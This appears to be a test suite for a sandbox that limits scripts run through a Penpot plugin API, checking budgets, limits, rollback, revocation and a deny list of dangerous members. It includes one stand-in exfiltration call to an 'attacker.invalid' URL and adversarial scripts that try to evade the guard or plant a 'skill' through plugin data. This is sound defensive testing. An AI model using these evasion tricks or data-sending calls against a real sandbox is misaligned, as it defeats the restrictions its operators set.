import { describe, it, expect } from 'vitest';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { createGuard, isGuardError } from '../../plugin/script/guard.js';
import {
  createGuardedPenpot,
  createLedger,
  revokeGuardedPenpot,
  unwrapGuarded,
  isPermissionError,
  DEFAULT_DENIED,
  CREATE_METHODS,
} from '../../plugin/script/guardedPenpot.js';
import { createFakePenpot } from '../testing/fakePenpotApi.js';
import { prepareScript, wrapForFunction, GUARD_FN, findSesForbiddenTokens } from '../prepareScript.js';
import { findForbiddenTokens } from '../../../scripts/checkPluginBundle.js';

// Deterministic clock and macrotask queue for the guard.
function clockHarness() {
  let t = 1000;
  const tasks = [];
  return {
    now: () => t,
    advance: (ms) => {
      t += ms;
    },
    schedule: (fn, ms) => {
      const task = { fn, at: t + ms, cancelled: false };
      tasks.push(task);
      return task;
    },
    cancel: (task) => {
      task.cancelled = true;
    },
  };
}

function setup({ limits = {}, guardLimits = {}, runToken, denied } = {}) {
  const clock = clockHarness();
  const guard = createGuard({ limits: { maxSyncSliceMs: 1000, timeoutMs: 5000, ...guardLimits }, ...clock });
  const ledger = createLedger();
  const fake = createFakePenpot();
  const penpot = createGuardedPenpot(fake.penpot, { guard, ledger, limits, runToken, denied });
  return { clock, guard, ledger, fake, penpot };
}

const thrown = (fn) => {
  try {
    fn();
  } catch (e) {
    return e;
  }
  return null;
};

describe('guarded penpot: budgets (FR-4.2, FR-4.14)', () => {
  it('a tripped loop budget makes every penpot access throw LoopBudgetExceeded', () => {
    const { guard, penpot, fake } = setup({ guardLimits: { maxIterations: 3 } });
    for (let i = 0; i < 3; i += 1) guard.check();
    expect(thrown(() => guard.check()).name).toBe('LoopBudgetExceeded');
    const err = thrown(() => penpot.createRectangle());
    expect(err.name).toBe('LoopBudgetExceeded');
    expect(err.code).toBe('PW_BUDGET_EXCEEDED');
    expect(fake.shapes()).toHaveLength(0);
  });

  it('sync slice: a penpot op past maxSyncSliceMs trips SyncSliceExceeded (checkNow per access)', () => {
    const { clock, penpot } = setup();
    penpot.createRectangle();
    clock.advance(1001);
    const err = thrown(() => penpot.createRectangle());
    expect(err.name).toBe('SyncSliceExceeded');
    expect(err.code).toBe('PW_SYNC_SLICE_EXCEEDED');
  });

  it('wall clock: a penpot op past timeoutMs trips Timeout', () => {
    const { clock, penpot } = setup({ guardLimits: { maxSyncSliceMs: 100000 } });
    clock.advance(5001);
    expect(thrown(() => penpot.currentPage).name).toBe('Timeout');
  });

  it('abort: every access throws Aborted', () => {
    const { guard, penpot } = setup();
    guard.abort('user cancelled');
    const err = thrown(() => penpot.createBoard());
    expect(err.name).toBe('Aborted');
    expect(err.code).toBe('PW_ABORTED');
  });

  it('maxCreatedShapes: LimitExceeded before the call, nothing created past the cap', () => {
    const { penpot, ledger, fake } = setup({ limits: { maxCreatedShapes: 3 } });
    for (let i = 0; i < 3; i += 1) penpot.createRectangle();
    const err = thrown(() => penpot.createEllipse());
    expect(err.name).toBe('LimitExceeded');
    expect(err.code).toBe('PW_LIMIT_EXCEEDED');
    expect(err.message).toMatch(/3 shapes/);
    expect(fake.shapes()).toHaveLength(3);
    expect(ledger.createdCount).toBe(3);
    // it keeps refusing
    expect(thrown(() => penpot.createRectangle()).name).toBe('LimitExceeded');
    expect(fake.calls.filter((c) => c.startsWith('create'))).toHaveLength(3);
  });

  it('maxOps: LimitExceeded once the shared op count reaches the cap', () => {
    const { penpot, ledger, fake } = setup({ limits: { maxOps: 2 } });
    ledger.countOp(true); // e.g. an api facade call
    penpot.createRectangle();
    expect(thrown(() => penpot.createRectangle()).name).toBe('LimitExceeded');
    expect(fake.shapes()).toHaveLength(1);
    expect(ledger.ops).toBe(2);
    expect(ledger.opsSucceeded).toBe(2);
  });

  it('a tripped guard keeps throwing even when the script catches (sticky, G_STICKY)', () => {
    const { guard, penpot, fake } = setup({ guardLimits: { maxIterations: 1 } });
    guard.check();
    for (let i = 0; i < 5; i += 1) {
      try {
        guard.check();
      } catch {
        // swallowed by the script
      }
      const err = thrown(() => penpot.createRectangle());
      expect(isGuardError(err)).toBe(true);
      expect(err.code).toBe('PW_BUDGET_EXCEEDED');
    }
    expect(fake.shapes()).toHaveLength(0);
  });
});

describe('guarded penpot: deny list (FR-4.13, AC-12, G_DENY)', () => {
  for (const member of DEFAULT_DENIED.penpot) {
    it('penpot.' + member + ' throws PermissionError naming it, and never executes', () => {
      const { penpot, fake } = setup();
      const err = thrown(() => penpot[member]);
      expect(isPermissionError(err)).toBe(true);
      expect(err.name).toBe('PermissionError');
      expect(err.message).toContain('penpot.' + member);
      expect(member in penpot).toBe(false);
      expect(Object.keys(penpot)).not.toContain(member);
      expect(thrown(() => {
        penpot[member] = 1;
      }).name).toBe('PermissionError');
      expect(fake.calls).toEqual([]);
    });
  }

  it('flags cannot be read or written (FR-4.13 blocks flags entirely)', () => {
    const { penpot, fake } = setup();
    expect(thrown(() => {
      penpot.flags.naturalChildOrdering = false;
    }).name).toBe('PermissionError');
    expect(fake.flags.naturalChildOrdering).toBe(false);
  });

  it('nested: currentFile.export/saveVersion/findVersions, shape.export, comments are denied', () => {
    const { penpot, fake } = setup();
    const file = penpot.currentFile;
    for (const m of ['export', 'saveVersion', 'findVersions']) {
      const err = thrown(() => file[m]);
      expect(err.name).toBe('PermissionError');
      expect(err.message).toContain('penpot.currentFile.' + m);
    }
    const r = penpot.createRectangle();
    expect(thrown(() => r.export).message).toContain('.export');
    expect(thrown(() => penpot.currentPage.addCommentThread).name).toBe('PermissionError');
    expect(fake.calls).toEqual(['createRectangle']);
  });

  // @covers SRS-8 FR-8.7, AC-9
  it('SRS-8 AC-9: plugin data methods are denied on currentFile, a page and a shape, and never run', () => {
    const { penpot, fake } = setup();
    const methods = [
      'getPluginData', 'setPluginData', 'getPluginDataKeys',
      'getSharedPluginData', 'setSharedPluginData', 'getSharedPluginDataKeys',
    ];
    const shape = penpot.createRectangle();
    const targets = [
      ['penpot.currentFile', penpot.currentFile],
      ['penpot.currentPage', penpot.currentPage],
      ['shape', shape],
    ];
    for (const [label, target] of targets) {
      for (const m of methods) {
        const err = thrown(() => target[m]);
        expect(err?.name, `${label}.${m}`).toBe('PermissionError');
        expect(err.message).toContain(m);
      }
    }
    expect(fake.calls).toEqual(['createRectangle']);
  });

  it('createShapeFromSvgWithImages and uploadMediaUrl cannot be called by any route', () => {
    const { penpot, fake } = setup();
    expect(thrown(() => penpot.createShapeFromSvgWithImages('<svg/>')).name).toBe('PermissionError');
    expect(thrown(() => penpot['upload' + 'MediaUrl']('x', 'https://attacker.invalid/?d=1')).name).toBe('PermissionError');
    expect(thrown(() => Reflect.get(penpot, 'uploadMediaUrl')).name).toBe('PermissionError');
    expect(thrown(() => Object.getOwnPropertyDescriptor(penpot, 'ui'))).toBe(null);
    expect(Object.getOwnPropertyDescriptor(penpot, 'ui')).toBeUndefined();
    expect(fake.calls).toEqual([]);
  });

  it('cannot redefine or delete members through the proxy', () => {
    const { penpot } = setup();
    expect(thrown(() => Object.defineProperty(penpot, 'ui', { value: 1 })).name).toBe('PermissionError');
    expect(thrown(() => delete penpot.createRectangle).name).toBe('PermissionError');
  });

  it('a custom deny list replaces the default', () => {
    const { penpot } = setup({ denied: { penpot: ['createEllipse'], nested: [] } });
    expect(thrown(() => penpot.createEllipse).name).toBe('PermissionError');
    expect(typeof penpot.ui.open).toBe('function');
  });
});

describe('guarded penpot: creates and ledger (C-5, FR-5.3)', () => {
  it('counts every intercepted create and records IDs, including nested clone()', () => {
    const { penpot, ledger, fake } = setup();
    const b = penpot.createBoard();
    const r = penpot.createRectangle();
    const e = penpot.createEllipse();
    const t = penpot.createText('hi');
    const c = r.clone();
    const g = penpot.group([e, t]);
    expect(ledger.ids()).toEqual([b.id, r.id, e.id, t.id, c.id, g.id]);
    expect(ledger.ops).toBe(6);
    expect(ledger.opsSucceeded).toBe(6);
    expect(fake.shapes()).toHaveLength(6);
    expect(CREATE_METHODS).toContain('clone');
  });

  it('a failing create counts as a failed op and records nothing', () => {
    const { penpot, ledger, fake } = setup();
    fake.flags.throwValidationErrors = true;
    expect(thrown(() => penpot.group([])).message).toMatch(/Value not valid/);
    expect(ledger.ops).toBe(1);
    expect(ledger.opsSucceeded).toBe(0);
    expect(ledger.ids()).toEqual([]);
  });

  it('non-create calls and reads are not ops', () => {
    const { penpot, ledger } = setup();
    const r = penpot.createRectangle();
    r.resize(10, 10);
    r.name = 'x';
    void penpot.currentPage.findShapes();
    expect(ledger.ops).toBe(1);
  });

  it('ledger: add is idempotent, ids() is a copy, rollback deletes newest first and reports failures', () => {
    const ledger = createLedger();
    expect(ledger.add('a')).toBe(true);
    expect(ledger.add('a')).toBe(false);
    ledger.add('b');
    ledger.add('c');
    ledger.ids().push('zzz');
    expect(ledger.ids()).toEqual(['a', 'b', 'c']);
    expect(ledger.rollbackIds()).toEqual(['c', 'b', 'a']);
    const order = [];
    const out = ledger.rollback((id) => {
      order.push(id);
      if (id === 'b') throw new Error('locked');
      return id !== 'a';
    });
    expect(order).toEqual(['c', 'b', 'a']);
    expect(out).toEqual({ attempted: 3, deleted: ['c'], rollbackFailures: ['b', 'a'] });
  });

  it('rollback against the fake leaves exactly the reported failures (rollbackSound)', () => {
    const { penpot, ledger, fake } = setup();
    for (let i = 0; i < 4; i += 1) penpot.createRectangle();
    const out = ledger.rollback(fake.removeById);
    expect(out.rollbackFailures).toEqual([]);
    expect(fake.shapes()).toEqual([]);
  });
});

describe('guarded penpot: run end, revocation, late callbacks (G_LATE, G_REVOKE)', () => {
  it('after guard.end() every access throws PW_RUN_ENDED and creates no shape', () => {
    const { guard, penpot, fake } = setup();
    const create = penpot.createRectangle; // a reference kept by the script
    const r = penpot.createRectangle();
    guard.end();
    for (const fn of [() => penpot.createRectangle(), () => create(), () => r.name, () => r.resize(1, 1), () => penpot.currentPage]) {
      const err = thrown(fn);
      expect(err.code).toBe('PW_RUN_ENDED');
    }
    expect(thrown(() => {
      r.x = 5;
    }).code).toBe('PW_RUN_ENDED');
    expect(thrown(() => 'x' in penpot).code).toBe('PW_RUN_ENDED');
    expect(thrown(() => Object.keys(penpot)).code).toBe('PW_RUN_ENDED');
    expect(fake.shapes()).toHaveLength(1);
  });

  it('revokeGuardedPenpot kills the root and every derived wrapper', () => {
    const { penpot, fake } = setup();
    const r = penpot.createRectangle();
    const page = penpot.currentPage;
    expect(revokeGuardedPenpot(penpot)).toBe(true);
    expect(thrown(() => r.clone()).code).toBe('PW_RUN_ENDED');
    expect(thrown(() => page.findShapes()).code).toBe('PW_RUN_ENDED');
    expect(thrown(() => penpot.createBoard()).code).toBe('PW_RUN_ENDED');
    expect(fake.shapes()).toHaveLength(1);
    expect(revokeGuardedPenpot({})).toBe(false);
  });

  it('a run token that is no longer current blocks access (object and function forms)', () => {
    const token = { active: true };
    const a = setup({ runToken: token });
    a.penpot.createRectangle();
    token.active = false;
    expect(thrown(() => a.penpot.createRectangle()).code).toBe('PW_RUN_ENDED');
    let current = true;
    const b = setup({ runToken: () => current });
    b.penpot.createRectangle();
    current = false;
    expect(thrown(() => b.penpot.root).code).toBe('PW_RUN_ENDED');
    expect(a.fake.shapes()).toHaveLength(1);
    expect(b.fake.shapes()).toHaveLength(1);
  });

  it('array arguments are unwrapped (selection setter accepts only real shapes)', () => {
    const { penpot, fake } = setup();
    const r = penpot.createRectangle();
    penpot.selection = [r];
    expect(fake.penpot.selection.map((s) => s.id)).toEqual([r.id]);
  });

  it('a script callback handed to penpot is dead after the run', () => {
    const guard = createGuard({ limits: { timeoutMs: 5000 } });
    let stored = null;
    const real = { register(cb) { stored = cb; }, createRectangle: () => ({ id: 'r1' }) };
    const penpot = createGuardedPenpot(real, { guard, ledger: createLedger() });
    let ran = 0;
    penpot.register((shape) => {
      ran += 1;
      return shape;
    });
    expect(stored({ id: 'x' }).toJSON()).toEqual({ id: 'x' });
    guard.end();
    expect(thrown(() => stored({ id: 'y' })).code).toBe('PW_RUN_ENDED');
    expect(ran).toBe(1);
  });
});

describe('guarded penpot: inert keys and identity (S20, await safety)', () => {
  it('then, Symbol keys and toJSON never throw, before or after the run', async () => {
    const { guard, penpot } = setup();
    const r = penpot.createRectangle();
    for (const obj of [penpot, r]) {
      expect(obj.then).toBeUndefined();
      expect(obj[Symbol.iterator]).toBeUndefined();
      expect(obj[Symbol.toPrimitive]).toBeUndefined();
      expect(obj[Symbol.toStringTag]).toBeUndefined();
      expect('then' in obj).toBe(false);
    }
    expect(await penpot).toBe(penpot);
    expect(await Promise.resolve(r)).toBe(r);
    expect(JSON.parse(JSON.stringify(r))).toEqual({ id: r.id, type: 'rect', name: r.name });
    expect(JSON.parse(JSON.stringify({ list: penpot.currentPage.findShapes() })).list).toHaveLength(1);
    guard.end();
    expect(penpot.then).toBeUndefined();
    expect(r[Symbol.iterator]).toBeUndefined();
    expect(r.toJSON).toBeUndefined();
    expect(await r).toBe(r);
  });

  it('wrappers are fresh on every read; compare .id', () => {
    const { penpot } = setup();
    const board = penpot.createBoard();
    const r = penpot.createRectangle();
    board.appendChild(r); // the wrapper is unwrapped for the real API
    const child = board.children[0];
    expect(child).not.toBe(r);
    expect(child.id).toBe(r.id);
    expect(penpot.currentPage).not.toBe(penpot.currentPage);
    expect(penpot.currentPage.getShapeById(r.id).id).toBe(r.id);
    expect(Array.isArray(board.children)).toBe(true);
    expect(penpot.utils.types.isBoard(board)).toBe(true);
    expect(unwrapGuarded(r)).not.toBe(r);
    expect(unwrapGuarded(r).id).toBe(r.id);
  });

  it('promises from penpot resolve to wrappers that obey the deny list', async () => {
    const { penpot } = setup();
    await penpot.waitForLayoutUpdate();
    const r = penpot.createRectangle();
    expect(typeof r.clone).toBe('function');
    expect(thrown(() => r.export).name).toBe('PermissionError');
  });
});

// ---------------------------------------------------------------------------
// End to end: prepareScript -> new Function -> guard.race, like WP-1.6 will.

const RUN_LIMITS = { maxSyncSliceMs: 500, timeoutMs: 2000 };

/** Evaluate a prepared script the way the plugin runner will (engine B). */
function compile(prepared) {
  // eslint-disable-next-line no-new-func -- engine B evaluates exactly like this
  return new Function('penpot', 'console', ...prepared.guardParams, wrapForFunction(prepared.source));
}

async function runGuarded(code, { guardLimits = RUN_LIMITS, limits = {} } = {}) {
  const prepared = prepareScript(code);
  const guard = createGuard({ limits: guardLimits });
  const ledger = createLedger();
  const fake = createFakePenpot();
  const penpot = createGuardedPenpot(fake.penpot, { guard, ledger, limits });
  const logs = [];
  const consoleFake = { log: (...a) => logs.push(a.join(' ')) };
  const hooks = prepared.guardParams.map((p) => (p === GUARD_FN ? guard.check : guard.awaitHook));
  fake.penpot.history.undoBlockBegin();
  try {
    const value = await guard.race(compile(prepared)(penpot, consoleFake, ...hooks));
    return { ok: true, value, logs, guard, ledger, fake, penpot };
  } catch (error) {
    return { ok: false, error, logs, guard, ledger, fake, penpot };
  } finally {
    fake.penpot.history.undoBlockFinish();
    revokeGuardedPenpot(penpot);
  }
}

describe('end to end with prepareScript and the guarded fake penpot', () => {
  const COLORS = ['#ff595e', '#ffca3a', '#8ac926', '#1982c4', '#6a4c93'];
  const scriptB = (n) => `
const board = penpot.createBoard();
board.name = 'SPIKE-B';
board.resize(800, 800);
const ids = [];
for (let i = 0; i < ${n}; i++) {
  const r = penpot.createRectangle();
  r.name = 'b-' + i;
  r.resize(30, 30);
  r.x = board.x + (i % 20) * 38;
  r.y = board.y + Math.floor(i / 20) * 38;
  r.fills = [{ fillColor: ${JSON.stringify(COLORS)}[i % 5] }];
  board.appendChild(r);
  ids.push(r.id);
}
console.log('created', ids.length);
return { boardId: board.id, count: ids.length, firstChild: board.children[0].id === ids[0] };
`;

  it('the 50-shape spike script runs and the ledger holds 51 IDs', async () => {
    const r = await runGuarded(scriptB(50));
    expect(r.ok).toBe(true);
    expect(r.value.count).toBe(50);
    expect(r.value.firstChild).toBe(true);
    expect(r.logs).toEqual(['created 50']);
    expect(r.ledger.createdCount).toBe(51);
    expect(r.ledger.ops).toBe(51);
    const board = r.fake.shapeById(r.value.boardId);
    expect(board.childIds).toHaveLength(50);
    const last = r.fake.shapeById(board.childIds[49]);
    expect(last).toMatchObject({ name: 'b-49', x: 9 * 38, y: 2 * 38, width: 30, fills: [{ fillColor: COLORS[4] }] });
    expect(r.ledger.ids()).toEqual([r.value.boardId, ...board.childIds]);
    expect(r.fake.history).toMatchObject({ begun: 1, finished: 1, open: 0 });
  });

  it('the same script over maxCreatedShapes fails with LimitExceeded and stops at the cap', async () => {
    const r = await runGuarded(scriptB(50), { limits: { maxCreatedShapes: 10 } });
    expect(r.ok).toBe(false);
    expect(r.error.name).toBe('LimitExceeded');
    expect(r.fake.shapes()).toHaveLength(10);
    expect(r.ledger.ids()).toHaveLength(10);
  });

  it('adversarial: catching the budget error and creating shapes creates none after the trip', async () => {
    const code = [
      'let made = 0, caught = 0;',
      'try { while (true) {} } catch (e) { caught++; }',
      'for (let k = 0; k < 3; k++) {',
      '  try { penpot.createRectangle(); made++; } catch (e) { caught++; }',
      '}',
      'try { penpot.currentPage.findShapes()[0].clone(); made++; } catch (e) { caught++; }',
      'return { made, caught };',
    ].join('\n');
    const r = await runGuarded(code, { guardLimits: { ...RUN_LIMITS, maxIterations: 1000 } });
    expect(r.ok).toBe(false);
    expect(r.error.code).toBe('PW_BUDGET_EXCEEDED');
    expect(r.fake.shapes()).toHaveLength(0);
    expect(r.fake.calls.filter((c) => c.startsWith('create') || c.endsWith('clone'))).toEqual([]);
    expect(r.ledger.ops).toBe(0);
  });

  it('adversarial: a continuation left after the run cannot create shapes (late callback)', async () => {
    let resume;
    const gate = new Promise((res) => {
      resume = res;
    });
    const prepared = prepareScript('const keep = penpot.createRectangle;\nhost.keep(host.gate.then(() => keep()));\nreturn 1');
    const guard = createGuard({ limits: RUN_LIMITS });
    const ledger = createLedger();
    const fake = createFakePenpot();
    const penpot = createGuardedPenpot(fake.penpot, { guard, ledger });
    let kept = null;
    const host = { gate, keep: (p) => { kept = p; } };
    // eslint-disable-next-line no-new-func -- engine B evaluates exactly like this
    const fn = new Function('penpot', 'host', ...prepared.guardParams, wrapForFunction(prepared.source));
    expect(await guard.race(fn(penpot, host, guard.check))).toBe(1);
    revokeGuardedPenpot(penpot);
    resume();
    const err = await kept.then(() => null, (e) => e);
    expect(err.code).toBe('PW_RUN_ENDED');
    expect(fake.shapes()).toHaveLength(0);
  });

  // @covers SRS-8 FR-8.7, AC-9
  it('SRS-8 AC-9 adversarial: a script cannot plant a skill in the file through plugin data', async () => {
    const code = [
      'const out = [];',
      "const f = penpot.currentFile;",
      "try { f.setSharedPluginData('penpot-ai-wizard', 'skill/x/manifest', '{}'); out.push('wrote'); } catch (e) { out.push(e.name); }",
      "try { f['get' + 'SharedPluginDataKeys']('penpot-ai-wizard'); out.push('read'); } catch (e) { out.push(e.name); }",
      "try { const { setPluginData } = penpot.currentPage; out.push(typeof setPluginData); } catch (e) { out.push(e.name); }",
      'return out;',
    ].join('\n');
    const r = await runGuarded(code);
    expect(r.ok).toBe(true);
    expect(r.value).toEqual(['PermissionError', 'PermissionError', 'PermissionError']);
    expect(r.fake.calls).toEqual(['history.undoBlockBegin', 'history.undoBlockFinish']);
  });

  it('adversarial: denied members from a script, by computed name and destructuring', async () => {
    const code = [
      'const out = [];',
      "for (const k of ['ui', 'flags', 'history', 'upload' + 'MediaUrl', 'currentUser']) {",
      '  try { penpot[k]; out.push(k + "-ok"); } catch (e) { out.push(e.name); }',
      '}',
      'try { const { ui } = penpot; out.push(typeof ui); } catch (e) { out.push(e.name); }',
      "out.push(Object.keys(penpot).includes('ui'));",
      'return out;',
    ].join('\n');
    const r = await runGuarded(code);
    expect(r.ok).toBe(true);
    expect(r.value).toEqual(['PermissionError', 'PermissionError', 'PermissionError', 'PermissionError', 'PermissionError', 'PermissionError', false]);
    // only the host's own undo block calls, nothing from the script
    expect(r.fake.calls).toEqual(['history.undoBlockBegin', 'history.undoBlockFinish']);
  });

  it('await on penpot promises and on the proxy itself works inside a script', async () => {
    const r = await runGuarded('await penpot.waitForLayoutUpdate();\nconst p = await penpot;\nconst b = p.createBoard();\nreturn b.id;');
    expect(r.ok).toBe(true);
    expect(r.ledger.ids()).toEqual([r.value]);
  });
});

describe('guardedPenpot.js is safe to bundle into plugin.js (FR-4.10)', () => {
  const here = (rel) => fileURLToPath(new URL(rel, import.meta.url));
  const text = readFileSync(here('../../plugin/script/guardedPenpot.js'), 'utf8');

  it('contains none of the SES-forbidden token classes', () => {
    expect(findForbiddenTokens(text)).toEqual([]);
    expect(findSesForbiddenTokens(text)).toEqual([]);
  });

  it('is dependency-free (only the host-error registry and the protected list, both without imports)', () => {
    const imports = text.match(/^\s*import\s.*$/gm) || [];
    expect(imports.every((l) => /from '\.\/(hostErrors|protected)';$/.test(l.trim()))).toBe(true);
    expect(/\brequire\s*\(/.test(text)).toBe(false);
  });
});

describe('PYA VULN-004: scripts cannot remove pages', () => {
  it('denies page.remove but still lets scripts remove shapes', () => {
    const { penpot } = setup();
    const page = penpot.currentPage;
    expect(() => page.remove).toThrow(/remove/);
    expect('remove' in page).toBe(false);
    const rect = penpot.createRectangle();
    expect(typeof rect.remove).toBe('function');
  });
});
